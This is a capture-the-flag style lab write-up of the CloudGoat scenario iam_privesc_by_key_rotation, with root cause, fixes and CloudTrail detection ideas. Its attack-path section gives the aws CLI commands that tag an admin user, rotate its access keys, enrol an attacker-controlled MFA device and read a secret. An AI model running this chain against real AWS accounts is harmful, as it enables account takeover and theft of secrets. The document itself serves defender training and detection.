# CloudGoat: iam_privesc_by_key_rotation

**Lesson for defenders:** if a user can both set a tag and manage credentials for whoever
holds that tag, they can tag a higher-privileged user and take over their account. Attacker-set
MFA is not real MFA.

| | |
|---|---|
| Weakness | A self-settable tag gates credential and MFA management over other users |
| ATT&CK | T1098.001 Additional Cloud Credentials, T1556.006 Modify Authentication (MFA), T1548 Abuse Elevation Control |
| Scenario | Rhino Security Labs CloudGoat `iam_privesc_by_key_rotation` |
| Account | `harbourline-sandbox`, Sydney |
| Date | 25 December 2026 |

## Root cause

The `manager` user has two policies: `TagResources` (can tag IAM users) and `SelfManageAccess`,
which allows access-key and MFA management on any user **tagged `developer=true`**. Nothing stops
manager from setting that tag on the `admin` user. The `admin` user can assume a role that reads
the target secret, but only with MFA. Because manager can also create and enable an MFA device
for a developer-tagged user, manager can satisfy the MFA check itself.

## Mapping first

Reading `manager`'s inline policies showed the tag condition
(`aws:ResourceTag/developer = true`) on the credential and MFA actions — the escalation hinges
on manager being able to set that tag on a more privileged user.

## Attack path

As `manager`:

1. Tag the admin user so the credential actions apply to it:

   ```
   aws iam tag-user --user-name admin_<id> --tags Key=developer,Value=true
   ```

2. Rotate the admin's access key to take over the account:

   ```
   aws iam delete-access-key --user-name admin_<id> --access-key-id <old>
   aws iam create-access-key --user-name admin_<id>      # new admin keys
   ```

3. The target role requires MFA, so manager (still allowed via the tag) registers an MFA device
   on the admin and enables it with two generated TOTP codes:

   ```
   aws iam create-virtual-mfa-device --virtual-mfa-device-name cg-mfa-<id>
   aws iam enable-mfa-device --user-name admin_<id> --serial-number <serial> \
       --authentication-code1 <totp t-30> --authentication-code2 <totp now>
   ```

As `admin` (new keys):

4. Assume the secret-reading role, presenting the MFA code, and read the secret:

   ```
   aws sts assume-role --role-arn <...secretsmanager...> --serial-number <serial> --token-code <totp>
   aws secretsmanager get-secret-value --secret-id <...>
   ```

The secret was retrieved. Its value is not kept in this repo.

## Fix

- **Separate tagging from credential management.** A user who can set a tag must not also get
  rights that are gated on that tag; that is a self-granted permission.
- **Do not let one user manage another's MFA or keys.** Credential self-service should be scoped
  to the user's own ARN (`${aws:username}`), not to a tag an attacker controls.
- **MFA must be enrolled by the account holder.** An admin or peer enabling MFA for someone else
  defeats the control.

## Detection

- `TagUser` followed by `CreateAccessKey` / `EnableMFADevice` on a *different* user, by the same
  principal, is a strong escalation signal.
- `CreateAccessKey`, `CreateVirtualMFADevice` or `EnableMFADevice` where the target user is not
  the caller is worth alerting on.
- Project 9 rule `aws_iam_mfa_device_registered` ([PR #2](https://github.com/Mannraj5/Project-9-Cloud-Detection-Engineering/pull/2)), live-validated: alerts on `CreateVirtualMFADevice` / `EnableMFADevice`, which in this lab (Identity Center handles MFA) are anomalous and are the key step in this chain.
